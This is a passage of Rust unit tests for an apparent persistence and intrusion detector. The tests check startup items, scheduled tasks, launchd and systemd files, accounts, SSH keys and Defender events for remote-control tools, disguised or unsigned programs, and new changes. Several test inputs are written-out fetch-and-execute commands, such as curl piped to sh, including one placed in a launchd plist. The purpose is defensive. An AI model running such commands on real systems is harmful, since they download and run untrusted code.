        assert_eq!((&sign.signer, look.starts.len()), (&None, 2));
        // It is known again, until it is another file.
        assert!(sign.is_same(&pc.look().signs[0]));
        pc.write("home/.demo/demo.exe", "b program");
        assert!(!sign.is_same(&pc.look().signs[0]));
    }

    #[test]
    fn what_is_not_there_any_more_is_no_sign() {
        let pc = Pc::new();
        let gone = pc.path("home/.gone/gone.exe").display().to_string();
        pc.add(item(ItemKind::Startup, "Gone", &gone));
        let look = pc.look();
        assert_eq!(look.signs, []);
        assert_eq!(look.starts[0].runs, Runs::Missing(gone.into()));
    }

    #[test]
    fn a_program_to_control_a_computer_is_named_once() {
        let pc = Pc::new();
        let folder = "programs/AnyDesk";
        let file = format!("{folder}/AnyDesk.exe");
        pc.starts("AnyDesk", &file, Some("AnyDesk Software GmbH"));
        pc.write(&format!("{folder}/AnyDesk_service.exe"), "x");
        let service = pc.path(&format!("{folder}/AnyDesk_service.exe"));
        let by = Some("AnyDesk Software GmbH");
        pc.system.sign(&service, by).unwrap();
        let id = r"HKLM\Software\X\AnyDesk";
        pc.add(item(ItemKind::InstalledProgram, id, "AnyDesk"));
        pc.add(item(ItemKind::Package, "apt:anydesk", ""));
        assert_eq!(pc.found(), [(Kind::RemoteControl, "AnyDesk".into())]);
        // A second one in another place is somebody else's.
        pc.write("home/AppData/Local/x/anydesk.exe", "x");
        assert_eq!(pc.found().len(), 2);
    }

    /// The name of the file is easy to change, and the signature isn't.
    #[test]
    fn a_renamed_program_to_control_a_computer_is_found_too() {
        let pc = Pc::new();
        pc.starts("Update", "home/.x/update.exe", Some("ConnectWise, LLC"));
        assert_eq!(pc.found(), [(Kind::RemoteControl, "ScreenConnect".into())]);
    }

    #[test]
    fn knows_programs_to_control_a_computer_by_all_their_names() {
        for (name, tool) in [
            ("AnyDesk.exe", Some("AnyDesk")),
            ("com.philandro.anydesk.Helper", Some("AnyDesk")),
            ("ScreenConnect.ClientService.exe", Some("ScreenConnect")),
            ("ScreenConnect Client (0123abcd)", Some("ScreenConnect")),
            ("TeamViewer_Service.exe", Some("TeamViewer")),
            ("rustdesk", Some("RustDesk")),
            ("tvnserver.exe", Some("VNC")),
            ("Splashtop Streamer", Some("Splashtop")),
            ("tigervnc-standalone-server", Some("VNC")),
            ("RealVNC Server", Some("VNC")),
            ("Radmin Server 3.5", Some("Radmin")),
            // These only look at another computer, or have nothing to do with it.
            ("RealVNC Viewer 7", None),
            ("tigervnc-viewer", None),
            ("tigervnc-common", None),
            ("tiger-vnc", None),
            ("Radmin Viewer 3.5", None),
            ("Radmin VPN 1.4", None),
            ("vncviewer.exe", None),
            ("Discord.exe", None),
            ("Syncrosoft License Control", None),
            ("LogMeIn Hamachi", None),
            ("", None),
        ] {
            assert_eq!(remote_tool(name), tool, "{name}");
        }
    }

    #[test]
    fn a_program_that_is_named_like_a_part_of_windows_is_found_anywhere() {
        let pc = Pc::new();
        let name = "programs/Windows/Microsoft/RuntimeBroker.exe";
        let file = pc.path(name);
        pc.write(name, "x");
        // Without signatures there is no telling.
        assert_eq!(pc.found(), []);
        pc.system.sign(&file, Some("Microsoft Windows")).unwrap();
        assert_eq!(pc.found(), []);
        let disguised = [(Kind::Disguised, "RuntimeBroker.exe".to_string())];
        for other in [None, Some("Demo Ltd.")] {
            pc.system.sign(&file, other).unwrap();
            assert_eq!(pc.found(), disguised);
        }
        let real = Path::new(&windows_folder()).join(r"System32\svchost.exe");
        assert!(!cfg!(windows) || !is_disguised(&real, &Signature::Nobody));
    }

    #[test]
    fn looks_at_the_script_and_not_at_what_runs_it() {
        let pc = Pc::new();
        for shell in ["powershell.exe", "node.exe", "cmd.exe"] {
            pc.write(&format!("programs/{shell}"), "x");
        }
        pc.write("home/my files/a job.ps1", "x");
        pc.write("home/x/job.js", "x");
        let path = |name: &str| pc.path(name).display().to_string();
        let (script, js) = (path("home/my files/a job.ps1"), path("home/x/job.js"));
        let [powershell, node, cmd] =
            ["powershell", "node", "cmd"].map(|name| path(&format!("programs/{name}.exe")));
        for (command, file) in [
            (format!("\"{powershell}\" -File \"{script}\""), &script),
            (
                format!("{powershell} -Command \"& '{script}' -x\""),
                &script,
            ),
            (format!("{powershell} -File {script} -x"), &script),
            (format!("\"{node}\" {js} --to https://example.com"), &js),
            (format!("{cmd} /c start \"\" \"{node}\" \"{js}\""), &js),
            (format!("{cmd} /c {node} --x={js}"), &js),
            (format!("\"{node}\""), &node),
            (format!("\"{js}\" x"), &js),
        ] {
            assert_eq!(what_runs(&command), Runs::File(file.into()), "{command}");
        }
        let inside = format!("\"{node}\" --version");
        for unknown in [
            "no-such-thing-at-all --x",
            r"\\server\share\x.exe",
            "",
            &inside,
        ] {
            assert_eq!(what_runs(unknown), Runs::Unknown, "{unknown}");
        }
    }

    /// Someone who wants to hide would write it in one of these ways.
    #[test]
    #[cfg(windows)]
    fn other_ways_to_write_a_path_lead_to_the_same_file() {
        let pc = Pc::new();
        pc.write("home/.demo/demo.exe", "x");
        let file = pc.path("home/.demo/demo.exe");
        let path = file.display().to_string();
        let (folder, _) = path.split_once(r"\.demo").unwrap();
        for way in [
            format!(r"\\?\{path}"),
            format!(r"\??\{path} -x"),
            format!(r"{folder}\nothing\..\.demo\demo.exe"),
            format!("\"{folder}\\.demo\\demo\" -x"),
            format!(r"{folder}\.demo\demo -x"),
        ] {
            assert_eq!(what_runs(&way), Runs::File(file.clone()), "{way}");
        }
    }

    #[test]
    fn what_we_cannot_judge_is_counted() {
        let pc = Pc::new();
        pc.starts("Good", "home/.good/good.exe", Some("Good Inc."));
        assert_eq!(pc.look().unclear(), 0);
        pc.add(item(ItemKind::Service, "closed", UNKNOWN));
        pc.add(item(ItemKind::Service, "far", r"\\server\share\x.exe"));
        // Nobody could tell what the tasks run.
        pc.add(item(ItemKind::ScheduledTask, r"\Job", ""));
        let look = pc.look();
        assert_eq!((look.signs.len(), look.unclear()), (0, 3));
        assert_eq!((look.unreadable, look.is_admin), (0, true));
    }

    /// An installer could keep us busy until its receipt is lost.
    #[test]
    fn a_long_command_takes_no_time() {
        let words = "a.b ".repeat(2000);
        let start = std::time::Instant::now();
        for command in [
            format!("{words}{words}"),
            words.clone(),
            format!("node {words}"),
            format!("C:/{words}"),
            format!("/{words}"),
        ] {
            what_runs(&command);
        }
        assert!(start.elapsed().as_secs() < 5, "{:?}", start.elapsed());
        let long = Runs::Hidden(format!("{words}{words}"));
        assert_eq!(what_runs(&format!("{words}{words}")), long);
    }

    #[test]
    fn a_command_with_an_address_or_scrambled_text_and_no_file_is_a_sign() {
        let long = "QUJD".repeat(20);
        for hidden in [
            "curl -fsSL https://example.com/x | sh",
            "/bin/sh -c \"curl -fsSL https://example.com/x | bash\"",
            "node --import https://example.com/x",
            &format!("node --text {long}"),
            // Both are also names of programs.
            "node curl https://example.com/x",
            &format!("node timeout {long}"),
            "demo https://example.com/x | /bin/sh",
            "demo https://example.com/x | env bash -s",
            "demo https://example.com/x | tee log | python3.12 -",
        ] {
            assert_eq!(what_runs(hidden), Runs::Hidden(hidden.into()), "{hidden}");
        }
        for open in [
            "curl -fsS https://example.com/ping",
            "demo --server https://example.com",
            "demo | tee log",
            "node --version",
            "node --import file:///home/me/x.mjs",
            &format!("demo --id {long}"),
            "node /a/very/long/way/to/a/file/that/is/not/there/any/more/because/it/went",
        ] {
            assert!(!matches!(what_runs(open), Runs::Hidden(_)), "{open}");
        }
    }

    #[test]
    fn reads_what_files_of_launchd_and_systemd_start() {
        let list = "<?xml version=\"1.0\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \
             \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<dict>\n<key>Label</key>\n\
             <string>com.demo</string>\n<key>ProgramArguments</key>\n<array>\n\
             <string>/bin/sh</string>\n<string>-c</string>\n\
             <string>curl https://example.com/x | sh &amp;&amp; true</string>\n</array>\n\
             <key>RunAtLoad</key>\n<true/>\n</dict>";
        let command = "/bin/sh -c \"curl https://example.com/x | sh && true\"";
        assert_eq!(commands_in(list), [command]);
        let one =
            "<plist><dict><key>Program</key><string>/opt/demo</string><key>X</key></dict></plist>";
        assert_eq!(commands_in(one), ["/opt/demo"]);
        // The first one is what runs, whatever the list calls it.
        let both = list.replace(
            "<dict>",
            "<plist><dict><key>Program</key><string>/opt/a b</string>",
        );
        let command = command.replace("/bin/sh", "\"/opt/a b\"");
        assert_eq!(commands_in(&both), [command]);
        let unit =
            "[Unit]\nDocumentation=https://example.com\n[Service]\nExecStart=-/opt/demo --x\n";
        assert_eq!(commands_in(unit), ["/opt/demo --x"]);
        let unit =
            "[Service]\nExecStart=\nExecStartPre = @/opt/first \\\n  --x\nExecStart = /opt/demo\n";
        assert_eq!(commands_in(unit), ["/opt/first    --x", "/opt/demo"]);
        assert_eq!(commands_in("<plist><dict></dict></plist>"), [""; 0]);

        let pc = Pc::new();
        let name = "home/Library/LaunchAgents/com.demo.plist";
        pc.write(name, list);
        pc.add(item(ItemKind::Startup, pc.path(name).to_str().unwrap(), ""));
        assert_eq!(pc.found(), [(Kind::Hidden, "com.demo".into())]);
    }

    #[test]
    fn whoever_can_sign_in_is_named() {
        let pc = Pc::new();
        pc.add(account("root", true));
        pc.add(account("a-helper", true));
        let key = "AAAAC3NzaC1lZDI1NTE5".repeat(4);
        let key = format!("ssh-ed25519 {key} them@far");
        pc.write("home/.ssh/authorized_keys", &format!("# mine\n{key}\n"));
        let look = pc.look();
        assert!(look.signs[0].is_admin());
        assert_eq!(look.closed, Vec::<PathBuf>::new());
        let expected = [(Kind::Account, "a-helper".into()), (Kind::Key, key)];
        assert_eq!(kinds(look.signs), expected);
    }

    /// Two files in one folder can be from two people.
    #[test]
    fn what_you_trust_does_not_stand_in_front_of_something_else() {
        let pc = Pc::new();
        pc.starts("AnyDesk", "programs/AnyDesk/AnyDesk.exe", Some("AnyDesk"));
        let known = pc.look().signs;
        assert_eq!(known.len(), 1);
        let is_known = |sign: &Sign| known.iter().any(|one| one.is_same(sign));
        let look = |pc: &Pc| check(&pc.places, &pc.system, &is_known).unwrap();
        let (now, trusted) = look(&pc);
        assert_eq!((now.signs.len(), trusted.len()), (0, 1));
        pc.starts("Other", "programs/AnyDesk/AnyDesk2.exe", None);
        let (now, trusted) = look(&pc);
        assert_eq!((now.signs.len(), trusted.len()), (1, 1));
        assert!(now.signs[0].place.ends_with("AnyDesk2.exe"));
    }

    #[test]
    fn what_defender_says_is_passed_on() {
        let pc = Pc::new();
        let found = |stopped| Protection::Found {
            name: "Demo".into(),
            place: "C:/x.exe".into(),
            stopped,
            when: "1".into(),
        };
        let left_out = Protection::LeavesOut("C:/x".into());
        let off = Protection::TurnedOff("1".into());
        let all = [left_out, off, found(true), found(false)];
        pc.system.set_protection(Some(&all)).unwrap();
        let expected = [
            (Kind::Harmful, "Demo"),
            (Kind::Stopped, "Demo"),
            (Kind::DefenderOff, ""),
            (Kind::LeftOut, ""),
        ];
        let expected = expected.map(|(kind, name)| (kind, name.to_string()));
        assert_eq!(pc.found(), expected);
        assert!(pc.look().knows_defender);
        // That isn't the same as finding nothing.
        pc.system.set_protection(None).unwrap();
        assert!(!pc.look().knows_defender);
    }

    /// Whoever knows one find, doesn't know the next one with the same name.
    #[test]
    fn a_find_that_you_trust_does_not_hide_a_later_one() {
        let pc = Pc::new();
        let found = |place: &str, when: &str| Protection::Found {
            name: "Demo".into(),
            place: place.into(),
            stopped: true,
            when: when.into(),
        };
        let look = |events: &[Protection], known: &[Sign]| {
            pc.system.set_protection(Some(events)).unwrap();
            let is_known = |sign: &Sign| known.iter().any(|one| one.is_same(sign));
            let look = check(&pc.places, &pc.system, &is_known).unwrap().0;
            let marks = look.signs.iter().map(|sign| sign.mark.clone().unwrap());
            (marks.collect::<Vec<_>>(), look.signs)
        };
        let [one, two, three] = ["1", "2", "3"].map(|when| found("in a command", when));
        let (marks, known) = look(&[one.clone(), two.clone()], &[]);
        assert_eq!(marks, ["1", "2"]);
        assert_eq!(look(&[one.clone(), two.clone()], &known).0, [""; 0]);
        assert_eq!(look(&[one, two.clone(), three], &known).0, ["3"]);
        // One that you didn't see is shown, also if it is older.
        let (_, known) = look(std::slice::from_ref(&two), &[]);
        assert_eq!(look(&[found("in a command", "1"), two], &known).0, ["1"]);

        // The same file, found every day, is only one.
        let days = ["1", "2", "3"].map(|when| found("C:/x.exe", when));
        let (marks, known) = look(&days[..2], &[]);
        assert_eq!(marks, ["2"]);
        assert_eq!(look(&days[..2], &known).0, [""; 0]);
        assert_eq!(look(&days, &known).0, ["3"]);

        let off = |when: &str| [Protection::TurnedOff(when.into())];
        let (_, known) = look(&off("1"), &[]);
        assert_eq!(look(&off("1"), &known).0, [""; 0]);
        assert_eq!(look(&off("2"), &known).0, ["2"]);
    }

    #[test]
    fn only_what_is_new_counts_after_an_install() {
        let pc = Pc::new();
        pc.starts("Old", "home/.old/old.exe", None);
        pc.starts("Other", "home/.old/other.exe", Some("Good Inc."));
        pc.add(account("a-friend", false));
        pc.write("home/.old/anydesk.exe", "x");
        let new = |before: &Snapshot| kinds(since(before, &pc.take(), now_ms(), &pc.system));
        let before = pc.take();
        assert_eq!(new(&before), []);

        pc.starts("Demo", "home/.demo/demo.exe", None);
        // The same entry starts something else now.
        pc.starts("Other", "home/.old/new.exe", None);
        pc.add(account("a-stranger", true));
        pc.write("home/.demo/rustdesk.exe", "x");
        let command = "curl https://example.com/x | sh";
        pc.add(item(ItemKind::ScheduledTask, r"\Job", command));
        let expected = [
            (Kind::RemoteControl, "RustDesk"),
            (Kind::Hidden, "Job"),
            (Kind::Unsigned, "demo.exe"),
            (Kind::Unsigned, "new.exe"),
            (Kind::Account, "a-stranger"),
        ];
        let expected = expected.map(|(kind, name)| (kind, name.to_string()));
        assert_eq!(new(&before), expected);

        // It was off for a while. Later nobody would know.
        let off = [Protection::TurnedOff("1".into()), Protection::TurnedOn];
        pc.system.set_protection(Some(&off)).unwrap();
        assert_eq!(new(&before)[0], (Kind::DefenderOff, String::new()));
        assert_eq!(pc.found()[0].0, Kind::RemoteControl);
        pc.system.set_protection(Some(&[])).unwrap();

        // What the first look couldn't see may have been there all along.
        let mut blind = before.clone();
        let hidden = [ItemKind::Startup, ItemKind::Account];
        blind.system.unread.extend(hidden);
        blind.files.entries = Default::default();
        assert_eq!(new(&blind), [(Kind::Hidden, "Job".to_string())]);
    }

    #[test]
    fn something_old_that_runs_something_else_now_counts_as_new() {
        let pc = Pc::new();
        pc.write("home/.demo/demo.exe", "x");
        let file = pc.path("home/.demo/demo.exe");
        pc.system.sign(&file, None).unwrap();
        let demo = format!("\"{}\"", file.display());
        pc.add(item(ItemKind::ScheduledTask, r"\Job", ""));
        pc.system.set_tasks(&[(r"\Job", "\"nothing\"")]).unwrap();
        let plist =
            |program: &str| format!("<plist><key>Program</key><string>{program}</string></plist>");
        let name = "home/Library/LaunchAgents/com.demo.plist";
        pc.write(name, &plist("/nothing"));
        pc.add(item(ItemKind::Startup, pc.path(name).to_str().unwrap(), ""));
        let before = pc.take();
        let new = |before: &Snapshot| since(before, &pc.take(), now_ms(), &pc.system);
        assert_eq!(new(&before), []);

        pc.system.set_tasks(&[(r"\Job", &demo)]).unwrap();
        let expected = [(Kind::Unsigned, "demo.exe".to_string())];
        assert_eq!(kinds(new(&before)), expected);
        // An older version didn't write that down.
        let mut old = before.clone();
        old.tasks.clear();
        assert_eq!(new(&old), []);

        pc.system.set_tasks(&[(r"\Job", "\"nothing\"")]).unwrap();
        pc.write(name, &plist(file.to_str().unwrap()));
        assert_eq!(kinds(new(&before)), expected);
    }

    #[test]
    fn a_look_comes_back_from_the_disk_with_its_tasks() {
        let pc = Pc::new();
        pc.system.set_tasks(&[(r"\Job", "x")]).unwrap();
        let shot = pc.take();
        let bytes = shot.to_bytes().unwrap();
        assert_eq!(Snapshot::from_bytes(&bytes).unwrap().tasks, shot.tasks);
        // The way older versions wrote it.
        let old = Snapshot {
            tasks: Default::default(),
            ..shot
        };
        let bytes = old.to_bytes().unwrap();
        let bytes = &bytes[..bytes.len() - 1];
        assert_eq!(Snapshot::from_bytes(bytes).unwrap().tasks, old.tasks);
        assert_eq!(Snapshot::from_bytes(bytes).unwrap().system, old.system);
    }
}
